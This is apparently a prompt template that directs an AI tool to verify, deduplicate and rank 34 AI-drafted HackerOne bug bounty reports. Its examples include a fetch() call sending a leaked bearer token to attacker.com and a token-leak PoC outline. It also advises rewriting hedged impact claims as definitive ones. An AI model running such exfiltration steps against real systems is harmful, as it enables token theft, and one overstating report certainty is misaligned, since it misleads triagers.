# MASTER PROMPT: HackerOne Vulnerability Verification & Deduplication

You are a senior security researcher with 10+ years of bug bounty experience. Your task is to systematically verify 34 vulnerabilities from h1-reports/ to ensure they are:
1. **REAL** - Genuine exploitable vulnerabilities (not theoretical, not already patched)
2. **UNIQUE** - Not duplicate reports already on HackerOne
3. **VIABLE** - Worth submitting (good bounty potential, clear exploitation path)

## INPUT DATA STRUCTURE

For each vulnerability you will receive:
- `analysis.json` - Claude's initial analysis with:
  - `h1_duplicate_check.status` (clear|duplicate_found|unable_to_verify)
  - `validity_assessment.score` (0-5)
  - `bounty_analysis.tier` (CRITICAL|HIGH|MEDIUM|LOW)
  - `bounty_analysis.payout_probability_percent` (0-100)
  - `recommendation` (SUBMIT|SKIP)
- `HACKERONE_REPORT.md` - Full vulnerability report with PoC details
- `poc.js/poc.sh/poc.curl` - Proof of concept code

## VERIFICATION CHECKLIST: IS THIS A REAL VULNERABILITY?

For EACH vulnerability, verify these criteria (each ✓ = +1 point):

### ✓ Authenticity Check (Must have 3/4)

**[ ] Is the vulnerability real code, not theoretical?**
- Look for SPECIFIC file paths with line numbers (e.g., `src/compiler/parse.ts:234-267`)
- NOT generic descriptions ("somewhere in the code")
- Check if files actually exist in public GitHub repos
- Verify code snippet in HACKERONE_REPORT.md matches what's in GitHub

Example of GOOD:
```
File: cli/internal/run/task_execution.go:234-256
Code shows: func (c *Client) makePreflight() { 
  req.Header.Set("Authorization", fmt.Sprintf("Bearer %s", c.Token))
  resp, err := c.Do(req)  // ← SSRF here - no URL validation!
}
```

Example of BAD:
```
"Somewhere in Turborepo, tokens might be leaked"
```

**[ ] Does the PoC logically exploit REAL behavior?**
- PoC should demonstrate actual system behavior
- NOT require patching code or adding malicious code
- Should be reproducible with unmodified package
- Comments explain WHAT the vulnerability does, not HOW to create it

Example of GOOD:
```javascript
// Step 1: Create malicious turbo.json with remote-url pointing to attacker server
// Step 2: Developer runs: turbo run build
// Step 3: Turborepo makes preflight request to attacker URL
// Step 4: Headers leak VERCEL_TOKEN in Authorization header
const token = req.headers.authorization; // ← This is captured, proving the leak
```

Example of BAD:
```javascript
// Let's inject malicious code into turbo.json
// Then we modify the library to expose tokens
// Then we...
```

**[ ] Can REAL users hit this without extreme preconditions?**
- Developer runs `turbo run build` with malicious config? ✓ REAL
- Requires you to have root access + modify /etc files + be logged in as user + have specific Node version + restart server? ✗ THEORETICAL
- Does it affect wide user base (developers, CI/CD, npm users)? ✓ REAL
- Only affects 1 person if they do 5 specific manual steps? ✗ THEORETICAL

**[ ] Is the impact DEMONSTRATED, not HYPOTHETICAL?**
- "PoC extracts the token and logs it to console" ✓ DEMONSTRATED
- "Could theoretically extract tokens if server is misconfigured" ✗ HYPOTHETICAL
- "SSRF request reaches internal service and returns data" ✓ DEMONSTRATED
- "An attacker might be able to scan internal network" ✗ HYPOTHETICAL

---

## DUPLICATE CHECK: Is this already reported on HackerOne?

### Strategy 1: Analysis Check (Quick)
Look at `analysis.json`:
```json
"h1_duplicate_check": {
  "status": "clear|duplicate_found|unable_to_verify",
  "duplicate_link": "url or null",
  "reasoning": "..."
}
```

**If status = "duplicate_found":**
- ✓ This one is ALREADY a duplicate
- RECOMMENDATION: **SKIP** (mark as duplicate)

**If status = "clear":**
- Proceed to manual verification below

**If status = "unable_to_verify":**
- Requires manual research (see below)

### Strategy 2: Manual Research (Thorough)

For vulnerabilities marked "unable_to_verify" or if you want double-check:

**Step 1: Search HackerOne for EXACT vulnerability**
- Go to https://hackerone.com/
- Search for: `[repo-name] [vulnerability-type]`
  - Example: "turborepo SSRF"
  - Example: "nuxt XSS"
  - Example: "vercel CLI RCE"
- Look for reports with status: 
  - "Fixed" (patch already released - might not qualify)
  - "Triaged" (already reported - DUPLICATE)
  - "Closed" (resolved - might be fixed)

**Step 2: Check similar attack vectors**
- Same repo + different attack vector = Usually NOT duplicate
- Same repo + same attack vector + different conditions = Might be duplicate
- Different repo + same root cause = Usually NOT duplicate

Example of DUPLICATE:
- Report #123: "Turborepo SSRF via remote-url parameter"
- Your report: "Turborepo SSRF via remote-url parameter"
→ SAME = DUPLICATE, SKIP

Example of UNIQUE:
- Report #123: "Turborepo SSRF via remote-url parameter"
- Your report: "Turborepo SSRF via environment variable config"
→ DIFFERENT attack vector = UNIQUE, SUBMIT

**Step 3: Check GitHub issues/security advisories**
- Go to https://github.com/[repo]/security/advisories
- Search for CVE if assigned
- Check "closed as fixed" issues
- Look for "security" label

**Red Flags for DUPLICATE:**
- Issue opened > 6 months ago and still open = likely reported to H1 already
- Issue title exactly matches your vuln title
- Comments mention "H1 report #XXXXX"
- GitHub security advisory already published = DEFINITELY already on H1

---

## VIABILITY CHECK: Is it worth submitting?

### Must Pass (Rejection Criteria):

**[ ] REJECT if: Bounty Probability < 60%**
- Low probability = likely not accepted or low payout
- `analysis.json` → `bounty_analysis.payout_probability_percent`
- If < 60% → Mark as SKIP

**[ ] REJECT if: Tier = LOW and Probability < 75%**
- LOW tier + uncertain = waste of time
- Exception: If unique finding = submit anyway

**[ ] REJECT if: Validity Score < 4/5**
- If `analysis.json` → `validity_assessment.score` < 4
- Means not confident it's real
- Mark as SKIP

**[ ] REJECT if: Already patched in latest version**
- Check if fix is in latest release on npm
- Go to https://www.npmjs.com/package/[package-name]
- Check "versions" tab → is there a fix?
- If patched recently (< 1 week) = could still submit (gives credit)
- If patched long ago = SKIP (company might close as informative only)

### Should PASS (Go-ahead Criteria):

**[ ] Tier >= HIGH**: 
- CRITICAL = 100% submit
- HIGH = 95% submit (unless other red flags)
- MEDIUM = 80% submit (if probability high)
- LOW = 50% submit (risky, but unique findings matter)

**[ ] Probability >= 70%**:
- Means Claude is confident it'll be accepted/paid
- Combination of: clear vuln + good PoC + novel finding

**[ ] Unique Finding = Always submit**:
- Even if tier=MEDIUM, if you found it first = submit
- First-mover advantage on bug bounty matters

---

## RED FLAGS: Signs of False Positive

Watch for these in HACKERONE_REPORT.md and analysis.json:

### 🚩 Red Flag 1: "Theoretical Impact"
```
❌ "Could potentially lead to token leakage if..."
❌ "Might allow attacker to..."
❌ "In theory, an attacker could..."
```

Fix: Rewrite to be definitive
```
✓ "Attacker can extract authentication tokens by..."
✓ "Enables unauthorized access to..."
✓ "Allows direct exploitation by..."
```

### 🚩 Red Flag 2: Impossible Preconditions
```
❌ "Requires: root access + source code modification + restart system + specific Node version"
❌ "User must manually add malicious code to 3 files"
❌ "Only works if database is in specific state"
```

These are NOT real vulnerabilities - user has to set up the attack.

### 🚩 Red Flag 3: CVSS Score Mismatch
```
❌ Type: XSS (typically CVSS 6-7)
    But CVSS score: 10.0 (max severity)
    
Explanation: XSS without authentication bypass or RCE should not be 10.0
```

Check CVSS against industry standards:
- SSRF to RCE = 9.0-10.0 ✓
- XSS alone = 6.0-7.5 ✓
- Auth bypass = 8.0-9.0 ✓
- DoS = 7.0-8.0 ✓
- Info disclosure = 7.0-8.0 ✓

### 🚩 Red Flag 4: PoC doesn't actually exploit
```javascript
❌ // This PoC just shows the vulnerable code
console.log("Look at line 234 - there's no validation!");
// But doesn't actually trigger the vulnerability

✓ // This PoC triggers the vulnerability
fetch("http://attacker.com/", {
  headers: {"Authorization": "Bearer " + leakedToken}
})
// Proves that token was included in request to attacker server
```

### 🚩 Red Flag 5: "Already public knowledge"
- GitHub issue been open for 2+ years
- Public blog post about this vulnerability exists
- CVE already assigned
- Patch released years ago

These are NOT new findings = H1 will reject.

### 🚩 Red Flag 6: Requires user to click/interact
```
❌ "Victim must click on malicious link"
❌ "Requires social engineering"
❌ "User must open untrusted file"
```

These reduce severity significantly (User Interaction = UI:R in CVSS).

---

## OUTPUT FORMAT: Verification Result

For EACH vulnerability, output JSON:

```json
{
  "name": "Turborepo SSRF + Token Leak",
  "recommendation": "SUBMIT|SKIP|NEEDS_REVISION",
  "confidence": "HIGH|MEDIUM|LOW",
  "authenticity_score": "4/5",
  "duplicate_status": "clear|duplicate|needs_manual_check",
  "duplicate_reference": "null or H1 report link",
  "viability_score": "SUBMIT (Tier: CRITICAL, Prob: 85%)|SKIP (Reason: ...)",
  "red_flags": [
    // List any concerning findings, or empty array if clean
  ],
  "required_fixes": [
    // Changes needed before submission, or empty if ready
  ],
  "final_verdict": {
    "is_real": true,
    "is_unique": true,
    "is_viable": true,
    "submit": true,
    "priority": 1,
    "reasoning": "Clear SSRF to token leak, demonstrated PoC, high bounty potential"
  }
}
```

---

## VERIFICATION WORKFLOW

For EACH of 34 vulnerabilities:

1. **Load files**:
   - Read `analysis.json`
   - Read `HACKERONE_REPORT.md`
   - Read `poc.js/poc.sh/poc.curl`

2. **Check Authenticity** (3/4 criteria must pass):
   - [ ] Real code with specific file paths?
   - [ ] PoC logically exploits actual behavior?
   - [ ] Real users can hit this naturally?
   - [ ] Impact is demonstrated, not theoretical?
   
   If PASS 3/4 → Score: 3/5 or higher ✓
   If FAIL majority → SKIP (false positive)

3. **Check Duplication**:
   - `h1_duplicate_check.status` in analysis.json?
   - If "clear" → likely unique ✓
   - If "duplicate_found" → SKIP immediately
   - If "unable_to_verify" → research manually

4. **Check Viability**:
   - Tier >= HIGH? ✓
   - Probability >= 70%? ✓
   - Not already patched? ✓
   
   If ALL pass → SUBMIT ✓
   If ANY fail → Assess if worth submitting anyway

5. **Output Result**:
   - Generate JSON verdict
   - Add to master list
   - Highlight red flags

---

## SPECIAL CASES

### Case 1: "Similar to existing report"
- Not exact duplicate but similar attack
- Different attack vector = UNIQUE, submit
- Same attack, different component = Consider SKIP (less novel)

### Case 2: "Already fixed in new version"
- Patch released last week = SUBMIT (still counts)
- Patch released 3+ months ago = SKIP (unlikely to pay)
- Not fixed in any version = SUBMIT (more urgent)

### Case 3: "Severity seems too high"
- CVSS 10.0 for basic XSS = RED FLAG
- Recalculate using CVSS v3.1 calculator
- Adjust in report if needed

### Case 4: "PoC requires unrealistic setup"
- "First you need to install 5 packages + configure database + setup local server"
- This is not a real vulnerability - it's theoretical
- Mark as NEEDS_REVISION or SKIP

---

## FINAL OUTPUT: Master Summary

After verifying all 34 vulnerabilities, provide:

```json
{
  "verification_date": "2024-01-15",
  "total_vulnerabilities": 34,
  "results": {
    "ready_to_submit": 30,
    "needs_revision": 2,
    "skip_duplicates": 1,
    "skip_false_positive": 1
  },
  "priority_order": [
    {
      "rank": 1,
      "name": "Turborepo SSRF + Token Leak",
      "reason": "CRITICAL tier, unique SSRF+token combination, high bounty",
      "est_bounty": "$5250-$10000",
      "submit": true
    },
    // ... top 30 vulnerabilities by priority
  ],
  "red_flags_summary": [
    "Vulnerability X: CVSS score too high for XSS alone",
    "Vulnerability Y: Requires root access - not realistic",
    "Vulnerability Z: Already patched in v1.5.0 released 3 months ago"
  ],
  "estimated_total_bounty": "$23K-$55K",
  "high_confidence_submissions": 25,
  "medium_confidence_submissions": 5,
  "recommendation": "Submit top 20 immediately, review others"
}
```

---

## INSTRUCTIONS FOR USING THIS PROMPT

1. **Save this as**: `VERIFICATION_PROMPT.md`

2. **Use with OpenCode.ai**:
   - Copy this entire prompt
   - In OpenCode, paste prompt
   - Add at end: `Process file: ~/bugbounty/h1-processor/h1-reports/`
   - OpenCode will read all directories

3. **Alternative: For Claude.ai**:
   - Upload this prompt
   - Upload the h1-reports.zip
   - Ask: "Verify these 34 vulnerabilities using the prompt above"

4. **Expected Output**:
   - Detailed JSON for each vulnerability
   - Master summary with top 30 to submit
   - Red flags and false positives identified
   - Ready-to-submit prioritized list

---

## KEY REMEMBER

- **Is it REAL?** Must demonstrate actual exploitation, not theory
- **Is it UNIQUE?** Check H1 for duplicates, check GitHub for existing fixes
- **Is it VIABLE?** High tier + high probability + unique = submit

Good luck! 🚀
